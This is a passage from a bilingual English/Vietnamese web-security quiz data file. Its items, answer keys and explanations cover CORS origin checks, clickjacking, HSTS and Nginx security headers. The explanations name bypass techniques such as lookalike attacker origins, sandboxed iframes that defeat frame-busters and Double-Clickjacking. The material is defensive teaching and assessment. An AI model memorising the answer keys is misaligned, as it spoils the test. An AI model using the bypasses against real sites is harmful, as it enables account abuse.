              "endsWith/unescaped regex fail (evil-labflow.vn, aXlabflowXvn); text/plain POST is a Simple Request that skips OPTIONS and ALREADY cancelled the booking before CORS hid the reply; match exact origins via Set.has(), return Vary: Origin, and own CORS in ONE layer.|||endsWith/regex thiếu thoát dấu chấm đều bị vượt (evil-labflow.vn, aXlabflowXvn); POST dạng text/plain là Simple Request bỏ qua OPTIONS nên ĐÃ huỷ lịch trên server trước khi CORS ẩn phản hồi; hãy khớp chính xác bằng Set.has(), trả Vary: Origin và đặt CORS ở đúng MỘT tầng.",
              "Omitting Vary: Origin only affects search-engine crawlers, not cache security; and to stop simple cross-origin POST requests from mutating server state, simply set Access-Control-Max-Age: 0 so browsers must send an OPTIONS preflight before every POST call.|||Thiếu Vary: Origin chỉ ảnh hưởng bộ thu thập tìm kiếm chứ không liên quan bảo mật cache; còn để ngăn lệnh POST đơn giản khác nguồn sửa dữ liệu server, chỉ cần đặt Access-Control-Max-Age: 0 để trình duyệt bắt buộc gửi OPTIONS trước mọi lệnh POST."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right: every piece of this scenario captures a core Lesson 5.2 rule. (1) Substring/sloppy regex Origin checks routinely fail (CWE-346): endsWith('labflow.vn') matches https://evil-labflow.vn, startsWith('https://labflow.vn') matches https://labflow.vn.evil.com, and an unescaped dot in regex matches any character (https://aXlabflowXvn). Always parse configured origins with new URL(o).origin at startup and check incoming req.headers.origin with exact Set.has(). (2) A POST with default text/plain body (or form-urlencoded/multipart) and no custom headers is a CORS Simple Request — the browser skips OPTIONS preflight and fires the POST directly at the server! The red Console error ONLY means the browser refused to let attacker JavaScript READ the response body AFTER the booking was already cancelled on the server — which is why CORS NEVER replaces Chapter 5.1 CSRF defenses. (3) Whenever Access-Control-Allow-Origin changes dynamically by request Origin, you MUST include Vary: Origin so CDNs/proxies/browser caches never serve Origin A's cached ACAO header to Origin B (or poison caches). (4) Duplicating CORS in both Nginx and Express often produces duplicate Access-Control-Allow-Origin headers that browsers reject outright — pick ONE owner (backend OR Nginx). A is the most tempting trap because developers routinely see red CORS errors in DevTools and assume the request never reached the backend, while proposing startsWith which is equally bypassable. B gets two fundamentals backwards (Set-Cookie is a forbidden response header name that JS can never read via Expose-Headers, and duplicating CORS across Nginx + Express breaks responses). D misunderstands both Vary: Origin (caching/security) and Access-Control-Max-Age (only caches preflight results; it never forces preflight on Simple Requests).|||C đúng: mọi mảnh ghép trong tình huống đều là quy tắc cốt lõi của Bài 5.2. (1) Kiểm Origin bằng cắt chuỗi hay regex cẩu thả rất dễ bị vượt (CWE-346): endsWith('labflow.vn') khớp cả https://evil-labflow.vn, startsWith('https://labflow.vn') khớp cả https://labflow.vn.evil.com, còn regex quên thoát dấu chấm khớp mọi ký tự (https://aXlabflowXvn). Hãy chuẩn hoá cấu hình bằng new URL(o).origin lúc khởi động rồi đối chiếu chính xác bằng Set.has(). (2) Lệnh POST mang thân text/plain (hoặc form-urlencoded/multipart) không có header tuỳ chỉnh là Simple Request (request đơn giản) — trình duyệt bỏ qua hẳn bước thăm dò OPTIONS và gửi thẳng POST tới server! Dòng lỗi đỏ trên Console CHỈ báo trình duyệt không cho JS của kẻ xấu ĐỌC câu trả lời SAU KHI lịch phòng trên server đã bị huỷ xong — vì vậy CORS không bao giờ thay thế được phòng thủ CSRF của Bài 5.1. (3) Bất cứ khi nào Access-Control-Allow-Origin thay đổi động theo Origin gửi lên, bắt buộc gửi Vary: Origin để CDN/proxy/cache trình duyệt không giao nhầm phản hồi mang ACAO của Origin A sang Origin B. (4) Đặt CORS ở cả Nginx lẫn Express dễ sinh hai dòng Access-Control-Allow-Origin trùng nhau khiến trình duyệt chặn luôn cả request hợp lệ — chỉ chọn đúng MỘT tầng nắm quyền. A là bẫy hấp dẫn nhất vì lập trình viên hay nhìn thấy lỗi đỏ CORS trên DevTools rồi tưởng request chưa hề tới backend, lại đề xuất startsWith vốn vẫn bị vượt dễ dàng. B sai hai điểm cơ bản (Set-Cookie là forbidden header không bao giờ lộ qua Expose-Headers, còn đặt trùng CORS ở cả hai tầng làm hỏng phản hồi). D hiểu nhầm cả Vary: Origin lẫn Access-Control-Max-Age (chỉ là thời gian cache kết quả preflight, không ép Simple Request chạy OPTIONS)."
          },
          {
            "question": "A sensitive account-deletion page on LabFlow relies on four controls: (1) a valid Synchronizer CSRF token inside the POST form, (2) a JS frame-buster <script>if (top !== self) top.location = self.location;</script>, (3) the HTTP header Content-Security-Policy: default-src 'self', and (4) the HTML tag <meta http-equiv=\"Content-Security-Policy\" content=\"frame-ancestors 'none'\"> (with NO HTTP frame-ancestors or X-Frame-Options header). Can an attacker still perform Clickjacking against this page, and how do you fix it properly?|||Trang xoá tài khoản nhạy cảm của LabFlow đang dựa vào bốn lớp kiểm soát: (1) Synchronizer CSRF token hợp lệ gắn sẵn trong form POST, (2) đoạn JS tự phá khung <script>if (top !== self) top.location = self.location;</script>, (3) HTTP header Content-Security-Policy: default-src 'self', và (4) thẻ HTML <meta http-equiv=\"Content-Security-Policy\" content=\"frame-ancestors 'none'\"> (KHÔNG có HTTP header frame-ancestors hay X-Frame-Options). Kẻ xấu có còn thực hiện Clickjacking trên trang này được không, và cách vá chuẩn là gì?",
            "options": [
              "No: the Synchronizer CSRF token blocks any mutation initiated from an attacker's page, and Content-Security-Policy: default-src 'self' automatically applies to frame-ancestors so external domains are forbidden from loading the page inside an <iframe>.|||Không: Synchronizer CSRF token chặn mọi thao tác kích hoạt từ trang kẻ xấu, còn Content-Security-Policy: default-src 'self' tự động kế thừa sang frame-ancestors nên các tên miền bên ngoài không thể tải trang này vào trong <iframe>.",
              "No: even if default-src does not govern framing, the <meta http-equiv=\"Content-Security-Policy\" content=\"frame-ancestors 'none'\"> tag together with the JavaScript frame-buster ensures the browser either blocks embedding or redirects out of the frame.|||Không: kể cả nếu default-src không điều khiển việc nhúng khung, thẻ <meta http-equiv=\"Content-Security-Policy\" content=\"frame-ancestors 'none'\"> cùng đoạn JavaScript frame-buster vẫn bảo đảm trình duyệt tự chặn hoặc thoát khỏi khung ngay lập tức.",
              "Yes, unless you keep the <meta> tag as the primary rule and add HTTP header X-Frame-Options: ALLOW-FROM https://labflow.vn, which modern Chrome, Firefox, and Safari enforce across all nested ancestor frames.|||Có, trừ khi bạn giữ thẻ <meta> đó làm luật chính và thêm HTTP header X-Frame-Options: ALLOW-FROM https://labflow.vn — đây là chỉ thị chuẩn mà Chrome, Firefox và Safari hiện đại cưỡng chế trên toàn bộ chuỗi khung cha lồng nhau.",
              "Yes (CWE-1021): the victim clicks your real UI (sending the valid CSRF token), <iframe sandbox=\"allow-forms\"> kills the JS frame-buster, and frame-ancestors neither inherits default-src nor works in <meta>; send HTTP CSP: frame-ancestors 'none' + X-Frame-Options: DENY.|||Có (CWE-1021): nạn nhân bấm ngay giao diện thật (tự gửi CSRF token hợp lệ), <iframe sandbox=\"allow-forms\"> vô hiệu JS frame-buster, còn frame-ancestors không kế thừa default-src và bị bỏ qua trong <meta>; hãy gửi HTTP header CSP: frame-ancestors 'none' + X-Frame-Options: DENY."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right: every one of those four \"protections\" collapses in real browsers (CWE-1021). (1) Clickjacking overlays your REAL page inside a transparent <iframe> over a decoy button, so when the victim clicks, your own page submits its genuine Synchronizer CSRF token. (2) Because the attacker controls the outer <iframe> tag, adding sandbox=\"allow-forms\" (disables JS while allowing form submission) or sandbox=\"allow-scripts allow-forms\" (runs JS while blocking top-level navigation without allow-top-navigation) kills classic JS frame-busters cleanly (historically shown after Twitter's 02/2009 \"Don't Click\" incident). (3) Per the W3C CSP spec, frame-ancestors NEVER falls back to default-src — even default-src 'none' still permits framing! (4) Browsers explicitly ignore frame-ancestors (and X-Frame-Options) inside HTML <meta http-equiv> tags; they ONLY work as real HTTP response headers. The production fix is sending HTTP Content-Security-Policy: frame-ancestors 'none' (obeyed by all modern browsers, overriding X-Frame-Options) alongside X-Frame-Options: DENY (fallback for older browsers). A is the most tempting trap because developers routinely assume CSRF tokens stop UI-redressing attacks and that default-src 'self' covers every CSP directive. B falls for two browser-spec myths (<meta> frame-ancestors and JS frame-busters). C recommends X-Frame-Options: ALLOW-FROM, which is obsolete and ignored by modern browsers (Chrome/Safari/Firefox).|||D đúng: cả bốn \"lớp bảo vệ\" đó đều sụp đổ trên trình duyệt thật (CWE-1021). (1) Clickjacking đặt chính trang THẬT của bạn vào một <iframe> trong suốt đè lên nút mồi, nên khi nạn nhân bấm chuột, chính trang bạn tự gửi kèm Synchronizer CSRF token hợp lệ. (2) Vì kẻ xấu nắm quyền viết thẻ <iframe> bên ngoài, chỉ cần gắn sandbox=\"allow-forms\" (tắt JS nhưng vẫn cho form gửi đi) hoặc sandbox=\"allow-scripts allow-forms\" (chạy JS nhưng chặn đổi top.location khi thiếu allow-top-navigation) là vô hiệu hoá gọn JS frame-buster (bài học sau sự cố Twitter \"Don't Click\" 02/2009). (3) Theo đặc tả W3C CSP, frame-ancestors KHÔNG BAO GIỜ kế thừa từ default-src — kể cả default-src 'none' vẫn cho nhúng khung bình thường! (4) Trình duyệt cố ý bỏ qua frame-ancestors (và X-Frame-Options) đặt trong thẻ <meta http-equiv>; chúng CHỈ có hiệu lực khi gửi bằng HTTP response header thật. Cách vá chuẩn là gửi HTTP header Content-Security-Policy: frame-ancestors 'none' (trình duyệt mới ưu tiên tuân theo và ghi đè X-Frame-Options) đi cặp X-Frame-Options: DENY (dự phòng trình duyệt cũ). A là bẫy hấp dẫn nhất vì rất nhiều người tin token CSRF chặn được Clickjacking và tưởng default-src 'self' phủ luôn mọi chỉ thị CSP. B mắc hai ảo giác về đặc tả trình duyệt (<meta> frame-ancestors và JS frame-buster). C khuyên dùng X-Frame-Options: ALLOW-FROM vốn đã lỗi thời và bị Chrome/Firefox/Safari bỏ qua."
          },
          {
            "question": "A university partner needs to embed a read-only room-schedule widget (GET /embed/room-schedule) inside https://portal.partner.edu.vn. To make it work, a Spring Boot 3 developer calls headers.frameOptions(f -> f.disable()) on the global SecurityFilterChain, while another teammate keeps X-Frame-Options: SAMEORIGIN across the whole app and wonders whether frame-ancestors 'none' also stops modern Double-Clickjacking (Paulos Yibelo, late 2024). Which architecture and assessment are CORRECT?|||Một trường đối tác cần nhúng widget xem lịch phòng chỉ-đọc (GET /embed/room-schedule) vào trang https://portal.partner.edu.vn. Để chạy được, một dev Spring Boot 3 gọi headers.frameOptions(f -> f.disable()) trên SecurityFilterChain toàn cục, còn một đồng đội khác giữ X-Frame-Options: SAMEORIGIN cho toàn bộ ứng dụng và thắc mắc liệu frame-ancestors 'none' có chặn luôn kỹ thuật Double-Clickjacking (Paulos Yibelo, cuối 2024) hay không. Kiến trúc và đánh giá nào ĐÚNG?",
            "options": [
              "Scope HTTP CSP: frame-ancestors https://portal.partner.edu.vn strictly to the read-only /embed route (two ordered Spring SecurityFilterChains) while keeping DENY/'none' elsewhere, layer SameSite + Sec-Fetch-Dest, and remember Double-Clickjacking uses window.open (bypassing frame-ancestors).|||Chỉ mở HTTP CSP: frame-ancestors https://portal.partner.edu.vn trên tuyến chỉ-đọc /embed (tách hai SecurityFilterChain theo @Order bên Spring), giữ DENY/'none' cho mọi tuyến khác, thêm SameSite + Sec-Fetch-Dest, và nhớ Double-Clickjacking dùng window.open (vượt frame-ancestors).",
              "Calling frameOptions().disable() globally in Spring Boot is required to allow any single partner embed, and adding a second Content-Security-Policy: frame-ancestors 'none' header in Nginx protects admin pages without breaking the widget; moreover, frame-ancestors 'none' stops Double-Clickjacking.|||Gọi frameOptions().disable() toàn cục bên Spring Boot là bắt buộc để mở một tuyến widget đối tác, còn thêm header Content-Security-Policy: frame-ancestors 'none' ở Nginx sẽ bảo vệ trang quản trị mà không làm gãy widget; hơn nữa frame-ancestors 'none' chặn luôn Double-Clickjacking.",
              "Sending X-Frame-Options: ALLOW-FROM https://portal.partner.edu.vn handles the widget across modern browsers, while X-Frame-Options: SAMEORIGIN on admin routes stays completely safe even if user-uploaded HTML/SVG files are served from the same host.|||Gửi X-Frame-Options: ALLOW-FROM https://portal.partner.edu.vn hỗ trợ tốt tuyến widget trên mọi trình duyệt mới, còn giữ X-Frame-Options: SAMEORIGIN ở trang quản trị hoàn toàn an toàn kể cả khi tệp HTML/SVG do người dùng tải lên được phục vụ trên cùng host.",
              "Once session cookies carry SameSite=Strict, framing headers like frame-ancestors and X-Frame-Options become redundant because browsers refuse to render any cross-site <iframe> and also block window.open popups from interacting with the target origin.|||Một khi cookie phiên đã đặt SameSite=Strict, các header chống nhúng khung như frame-ancestors và X-Frame-Options trở nên dư thừa vì trình duyệt sẽ từ chối hiển thị mọi <iframe> khác site đồng thời chặn luôn popup window.open tương tác với trang đích."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: disabling framing headers globally just to support one partner widget exposes every login, OAuth consent, and admin page to Clickjacking! The right pattern is route-aware isolation: put read-only embeds on a dedicated path (/embed/room-schedule) with an explicit HTTP Content-Security-Policy: frame-ancestors https://portal.partner.edu.vn (which checks EVERY frame up the ancestor chain, unlike X-Frame-Options), and lock down all sensitive routes with frame-ancestors 'none' + X-Frame-Options: DENY (in Spring Security 6, split into an @Order(1) SecurityFilterChain scoped to /embed/** and an @Order(2) default chain keeping framing denied). Layer SameSite=Lax/Strict cookies and server-side Sec-Fetch-Dest: iframe inspection for defense in depth. Finally, Double-Clickjacking (published by Paulos Yibelo in late 2024) does NOT use an <iframe> at all — it uses window.open() and swaps/closes windows between the first and second click of a double-click, bypassing frame-ancestors, which is why critical actions still need step-up confirmation or re-authentication. B is the most tempting trap because developers often try to patch a global disable() by adding CSP in Nginx — forgetting that when BOTH Nginx and the app send separate CSP headers, browsers enforce the INTERSECTION (strictest rule), breaking the partner widget, AND frame-ancestors does not stop window.open Double-Clickjacking. C relies on obsolete ALLOW-FROM and forgets that same-host uploaded HTML/SVG (as seen in the 14/11/2026 lab lesson) is same-origin and bypasses X-Frame-Options: SAMEORIGIN. D is wrong: SameSite=Strict drops cookies on cross-site iframes, but does NOT stop the iframe from rendering (public forms, login/OAuth flows, or same-site subdomains still get framed).|||A đúng: tắt header chống khung trên toàn cục chỉ để phục vụ một widget đối tác sẽ mở toang trang đăng nhập, trang cấp quyền OAuth và trang quản trị cho Clickjacking! Cách làm đúng là tách chính sách theo tuyến: đặt widget chỉ-đọc ở đường dẫn riêng (/embed/room-schedule) với HTTP header Content-Security-Policy: frame-ancestors https://portal.partner.edu.vn (kiểm toàn bộ chuỗi khung cha lồng nhau, điều X-Frame-Options không làm nổi), và khoá cứng mọi tuyến nhạy cảm bằng frame-ancestors 'none' + X-Frame-Options: DENY (bên Spring Security 6 tách hai @Bean SecurityFilterChain: @Order(1) cho /embed/** và @Order(2) mặc định khoá khung). Xếp thêm cookie SameSite=Lax/Strict và kiểm Sec-Fetch-Dest: iframe phía server để phòng thủ nhiều lớp. Cuối cùng, Double-Clickjacking (Paulos Yibelo công bố cuối 2024) KHÔNG dùng <iframe> mà dùng window.open() tráo/đóng cửa sổ giữa cú bấm 1 và cú bấm 2 để vượt frame-ancestors — nên thao tác trọng yếu vẫn cần xác thực lại hoặc bước xác nhận an toàn. B là bẫy hấp dẫn nhất vì lập trình viên hay vá kiểu \"gắn thêm CSP trên Nginx\" sau khi disable() toàn cục — quên rằng khi CẢ Nginx và app cùng gửi hai header CSP riêng, trình duyệt lấy PHẦN GIAO (chặt nhất) làm gãy luôn widget đối tác, đồng thời frame-ancestors không chặn được Double-Clickjacking qua window.open. C dùng ALLOW-FROM đã lỗi thời và quên rằng tệp HTML/SVG tải lên cùng host là same-origin nên vượt qua X-Frame-Options: SAMEORIGIN. D sai: SameSite=Strict chỉ bỏ cookie trên iframe khác site chứ không ngăn hiển thị iframe (form công khai, đăng nhập hay subdomain cùng site vẫn bị nhúng)."
          },
          {
            "question": "A production Nginx + Node.js deployment already redirects HTTP to HTTPS via 301 and sends X-Content-Type-Options: nosniff. The team now plans two things: (1) enable Strict-Transport-Security: max-age=31536000; includeSubDomains; preload on Day 1 across both production and local HTTPS dev (https://localhost:8443); (2) skip downgrading uploaded HTML/SVG Content-Type (the R2 presigned upload bug reproduced on a MinIO lab on 14/11/2026) because \"nosniff already stops uploaded files from executing as XSS\". Which evaluation is ACCURATE?|||Một hệ thống Nginx + Node.js trên production đã redirect 301 từ HTTP sang HTTPS và gửi X-Content-Type-Options: nosniff. Nhóm dự định làm hai việc: (1) bật ngay Strict-Transport-Security: max-age=31536000; includeSubDomains; preload từ ngày đầu trên cả production lẫn môi trường dev HTTPS cục bộ (https://localhost:8443); (2) bỏ qua bước hạ Content-Type cho tệp HTML/SVG tải lên (lỗi ký sẵn R2 tái hiện trên MinIO lab ngày 14/11/2026) vì \"đã có nosniff chặn tệp upload chạy XSS rồi\". Đánh giá nào dưới đây CHÍNH XÁC?",
            "options": [
              "A 301 redirect already prevents SSL stripping so HSTS is optional; if enabled, turning preload on for https://localhost:8443 is harmless across other ports, and nosniff stops browsers from executing uploaded files even when the server sends Content-Type: text/html.|||Chuyển hướng 301 đã chặn trọn SSL stripping nên HSTS chỉ là tuỳ chọn; nếu bật thì gắn preload cho https://localhost:8443 không ảnh hưởng các cổng khác, và nosniff ngăn trình duyệt chạy tệp upload kể cả khi server gửi Content-Type: text/html.",
              "Browsers enforce HSTS immediately from the first HTTP 301 response, so enabling max-age=31536000; includeSubDomains; preload on Day 1 is safest and can be rolled back in minutes if an old HTTP subdomain breaks, while nosniff neutralizes SVG uploads automatically.|||Trình duyệt áp dụng HSTS ngay từ phản hồi HTTP 301 đầu tiên, nên bật thẳng max-age=31536000; includeSubDomains; preload từ ngày đầu là an toàn nhất và gỡ lại trong vài phút nếu subdomain HTTP cũ hỏng, còn nosniff tự vô hiệu tệp SVG tải lên.",
              "301 still exposes the first HTTP request to SSL stripping; HSTS (RFC 6797) is host-scoped (locking http://localhost:3000 too) so stage it on production HTTPS only (start max-age=300, avoid premature preload); nosniff still runs server-labeled text/html or image/svg+xml, so downgrade uploads to application/octet-stream + attachment.|||301 vẫn hở gói HTTP đầu cho SSL stripping; HSTS (RFC 6797) gắn theo host (ép luôn http://localhost:3000 sang HTTPS) nên chỉ bật từng bước trên HTTPS production (từ max-age=300, đừng preload vội); nosniff vẫn chạy tệp mà server gán text/html hay image/svg+xml nên vẫn phải hạ về application/octet-stream + attachment.",
              "HSTS is scoped per (host + port) pair so enabling it on https://localhost:8443 never affects http://localhost:3000; meanwhile, X-Content-Type-Options: nosniff automatically rewrites any server-declared image/svg+xml or text/html upload into text/plain inside the browser.|||HSTS gắn theo từng cặp (host + port) nên bật trên https://localhost:8443 không ảnh hưởng http://localhost:3000; trong khi đó X-Content-Type-Options: nosniff tự động đổi mọi tệp upload mà server khai báo là image/svg+xml hay text/html sang text/plain ngay trong trình duyệt."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right: (1) A 301 HTTP -> HTTPS redirect runs only AFTER the browser already sent the first unencrypted HTTP request, leaving users open to SSL stripping on public Wi-Fi (demonstrated by Moxie Marlinspike's sslstrip at Black Hat DC in 02/2009, leading to RFC 6797 in 11/2012). (2) Per RFC 6797, browsers MUST ignore HSTS received over plaintext HTTP (or invalid TLS), AND HSTS applies to the HOST regardless of port — so sending HSTS from https://localhost:8443 locks your browser out of http://localhost:3000 and http://localhost:5173! Always enable HSTS only on production HTTPS, rolling out in 4 stages: max-age=300 -> audit every subdomain before includeSubDomains -> raise to 1 year (31536000; MDN recommends 2 years 63072000 for preload) -> only submit to HSTS Preload when certain HTTPS is permanent (removal takes months, whereas non-preloaded domains can roll back immediately via Strict-Transport-Security: max-age=0 over valid HTTPS). (3) X-Content-Type-Options: nosniff disables MIME sniffing and blocks <script>/<link rel=\"stylesheet\"> from executing non-JS/CSS responses (such as JSON), but it trusts the server's explicit Content-Type! If an upload endpoint signs or serves text/html or image/svg+xml (like the 14/11/2026 R2 presign lab lesson), nosniff still renders it — so always pair nosniff with downgrading active uploads to application/octet-stream + Content-Disposition: attachment. B is the most tempting trap because developers often assume HSTS works on HTTP 301 and can be toggled off instantly after preloading. A underestimates SSL stripping and overestimates nosniff. D misstates both HSTS scoping (it is host-scoped, NOT port-scoped) and nosniff behavior.|||C đúng: (1) Chuyển hướng 301 HTTP -> HTTPS chỉ diễn ra SAU KHI trình duyệt đã bắn gói HTTP bản rõ đầu tiên ra mạng, mở khe cho đòn SSL stripping trên Wi-Fi công cộng (như màn trình diễn sslstrip của Moxie Marlinspike tại Black Hat DC 02/2009, dẫn tới chuẩn RFC 6797 tháng 11/2012). (2) Theo RFC 6797, trình duyệt BẮT BUỘC bỏ qua HSTS nhận qua HTTP thuần (hoặc TLS lỗi), VÀ HSTS gắn theo TÊN HOST chứ không theo port — nên gửi HSTS từ https://localhost:8443 sẽ ép luôn http://localhost:3000 và http://localhost:5173 sang HTTPS! Do đó chỉ bật HSTS trên HTTPS production và đi theo 4 giai đoạn: max-age=300 -> rà sạch mọi subdomain trước khi bật includeSubDomains -> tăng lên 1 năm (31536000; MDN khuyến nghị 2 năm 63072000 nếu preload) -> chỉ nộp HSTS Preload khi chắc chắn dùng HTTPS vĩnh viễn (rút khỏi preload mất nhiều tháng, trong khi tên miền chưa preload quay đầu được ngay bằng Strict-Transport-Security: max-age=0 qua HTTPS hợp lệ). (3) X-Content-Type-Options: nosniff tắt MIME sniffing và chặn thẻ <script>/<link rel=\"stylesheet\"> chạy các phản hồi không phải JS/CSS (như JSON), nhưng nó TIN theo Content-Type do chính server khai! Nếu tuyến upload ký/trả text/html hay image/svg+xml (như bài học lab ký sẵn R2 ngày 14/11/2026), nosniff vẫn cho chạy bình thường — nên luôn phải ghép nosniff với việc hạ tệp rủi ro về application/octet-stream + Content-Disposition: attachment. B là bẫy hấp dẫn nhất vì nhiều người tưởng HSTS ăn ngay trên HTTP 301 và preload bật xong tắt lại được trong vài phút. A đánh giá thấp SSL stripping và thổi phồng tác dụng nosniff. D nói sai cả phạm vi HSTS (theo host, KHÔNG theo port) lẫn hành vi của nosniff."
          },
          {
            "question": "After deploying a new Nginx config, you run curl -sI https://app.example/static/app.js and curl -sI https://app.example/not-found (404) and discover that BOTH responses are missing every security header! In nginx.conf, the server { } block has add_header Strict-Transport-Security ...; add_header X-Content-Type-Options \"nosniff\"; add_header X-XSS-Protection \"1; mode=block\"; add_header Cross-Origin-Opener-Policy \"same-origin\"; (without the always keyword), while location /static/ { add_header Cache-Control \"public, max-age=86400\"; } sets its own header. Meanwhile, the password-reset page uses Referrer-Policy: unsafe-url and the Google Sign-In popup suddenly hangs. What caused ALL FOUR issues and how do you fix them?|||Sau khi deploy cấu hình Nginx mới, bạn chạy curl -sI https://app.example/static/app.js và curl -sI https://app.example/not-found (404) thì phát hiện CẢ HAI phản hồi đều mất sạch mọi header bảo mật! Trong nginx.conf, khối server { } có add_header Strict-Transport-Security ...; add_header X-Content-Type-Options \"nosniff\"; add_header X-XSS-Protection \"1; mode=block\"; add_header Cross-Origin-Opener-Policy \"same-origin\"; (không có từ khoá always), còn khối location /static/ { add_header Cache-Control \"public, max-age=86400\"; } tự đặt một header riêng. Đồng thời trang đặt lại mật khẩu đang để Referrer-Policy: unsafe-url và nút Đăng nhập Google dạng popup bỗng bị treo im. Nguyên nhân của CẢ BỐN vấn đề và cách sửa chuẩn là gì?",
            "options": [
              "Nginx automatically merges parent add_header directives into child location blocks and 404 responses, so the curl output is a stale proxy cache; the Google popup hangs because of X-Content-Type-Options: nosniff, whereas X-XSS-Protection: 1; mode=block and Referrer-Policy: unsafe-url follow current OWASP guidance.|||Nginx tự động gộp mọi chỉ thị add_header của khối cha vào khối con location lẫn phản hồi 404 nên kết quả curl chỉ là cache proxy cũ; popup Google treo là do X-Content-Type-Options: nosniff, còn X-XSS-Protection: 1; mode=block và Referrer-Policy: unsafe-url đúng khuyến nghị OWASP hiện nay.",
              "Any add_header inside location /static/ WIPES OUT inherited server headers (re-include a shared snippet), and omitting always drops headers on 404/500; also set X-XSS-Protection: 0, COOP: same-origin-allow-popups for OAuth popups, and Referrer-Policy: strict-origin-when-cross-origin (no-referrer on reset pages).|||Bất kỳ add_header nào trong location /static/ đều XOÁ SẠCH header kế thừa từ khối server (hãy include lại snippet chung), còn thiếu always làm trang 404/500 mất header; đồng thời đặt X-XSS-Protection: 0, COOP: same-origin-allow-popups cho popup OAuth và Referrer-Policy: strict-origin-when-cross-origin (no-referrer ở trang đặt lại mật khẩu).",
              "Simply adding the always keyword inside the parent server { } block makes Nginx preserve every security header on both /static/ and 404 pages without touching location /static/; keep COOP: same-origin and X-XSS-Protection: 1; mode=block intact, and only change Referrer-Policy to origin-when-cross-origin.|||Chỉ cần thêm từ khoá always trong khối server { } cha là Nginx tự giữ đủ mọi header bảo mật cho cả /static/ lẫn trang 404 mà không cần sửa location /static/; giữ nguyên COOP: same-origin cùng X-XSS-Protection: 1; mode=block, chỉ cần đổi Referrer-Policy sang origin-when-cross-origin.",
              "curl -sI sends HEAD requests from which Nginx intentionally strips security headers, so switch to curl -s without flags; and deleting all headers in Nginx while calling default helmet() in Express automatically fixes the Google OAuth popup as well as every Nginx-served static and 404 response.|||curl -sI gửi request HEAD vốn bị Nginx cố ý cắt sạch security headers nên phải đổi sang curl -s không cờ; và chỉ cần xoá hết header trên Nginx rồi gọi helmet() mặc định trong Express là tự động sửa xong popup Google OAuth cùng mọi phản hồi tệp tĩnh và trang 404 do Nginx phục vụ."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right: this hits four famous production traps from Lesson 5.4. (1) Nginx add_header inheritance is all-or-nothing: the moment a child location /static/ block declares even ONE add_header (like Cache-Control), Nginx discards EVERY add_header inherited from server { }! Fix by putting your security headers in a shared snippet (e.g., /etc/nginx/snippets/security-headers.conf) and including it inside every location block that defines add_header. (2) Without the always keyword, Nginx only sends add_header on 200/201/204/206/301/302/303/304/307/308 — leaving 400/401/403/404/500 responses completely unarmored! (3) X-XSS-Protection: 1; mode=block is deprecated and can introduce XS-Leaks side-channel issues — OWASP and Helmet v4+ explicitly set X-XSS-Protection: 0. (4) Cross-Origin-Opener-Policy: same-origin severs window.opener across origins, breaking OAuth sign-in popups that postMessage tokens back — switch to same-origin-allow-popups on pages that launch OAuth popups. (5) Referrer-Policy: unsafe-url leaks full URLs (including query-string reset tokens!) to external links/subresources — use strict-origin-when-cross-origin globally, no-referrer on sensitive/token pages, and avoid secrets in URLs. C is the most tempting trap because adding always fixes 404/500 but does NOTHING to fix Nginx's child location add_header wipeout, AND leaves deprecated X-XSS-Protection: 1; mode=block and broken OAuth COOP in place. A gets every Nginx and OWASP rule backwards. D is wrong about curl -sI (it works great for inspecting headers, alongside curl -s -D - -o /dev/null when an endpoint rejects HEAD) AND default helmet() sets COOP: same-origin (still breaking Google OAuth popups!) and never covers static files served directly by Nginx.|||B đúng: tình huống này gói gọn bốn cái bẫy production kinh điển của Bài 5.4. (1) Quy tắc kế thừa add_header của Nginx là \"được ăn cả, ngã về không\": hễ khối con location /static/ viết dù chỉ MỘT dòng add_header (như Cache-Control), Nginx sẽ HUỶ TOÀN BỘ add_header kế thừa từ khối server { } cha! Cách sửa là gom bộ header bảo mật vào tệp snippet chung (vd /etc/nginx/snippets/security-headers.conf) rồi include lại trong mọi khối location có add_header riêng. (2) Thiếu từ khoá always khiến Nginx chỉ gửi add_header cho các mã 200/201/204/206/301/302/303/304/307/308 — bỏ trống hoàn toàn trên 400/401/403/404/500! (3) X-XSS-Protection: 1; mode=block đã bị khai tử và còn gây rủi ro kênh bên XS-Leaks — cả OWASP lẫn Helmet v4+ đều đặt rõ X-XSS-Protection: 0. (4) Cross-Origin-Opener-Policy: same-origin cắt đứt window.opener khác nguồn, làm treo popup đăng nhập OAuth dùng postMessage — hãy đổi sang same-origin-allow-popups ở các trang mở popup OAuth. (5) Referrer-Policy: unsafe-url làm rò trọn URL (gồm cả token đặt lại mật khẩu trong query string!) sang link/tài nguyên ngoài — hãy dùng strict-origin-when-cross-origin làm mặc định, nâng lên no-referrer ở trang nhạy cảm/chứa token và tránh đặt bí mật trên URL. C là bẫy hấp dẫn nhất vì thêm always chỉ sửa được trang 404/500 mà KHÔNG cứu được khối con location /static/ bị xoá sạch header kế thừa, đồng thời vẫn giữ X-XSS-Protection: 1; mode=block lỗi thời và COOP làm hỏng popup OAuth. A nói ngược mọi quy tắc Nginx và OWASP. D sai về curl -sI (rất chuẩn để đọc header, kết hợp curl -s -D - -o /dev/null nếu tuyến từ chối HEAD) và mặc định helmet() vẫn đặt COOP: same-origin (vẫn treo popup Google OAuth) cũng như không bao phủ tệp tĩnh do Nginx phục vụ trực tiếp."
          }
        ]
      },
    },
  ],
};
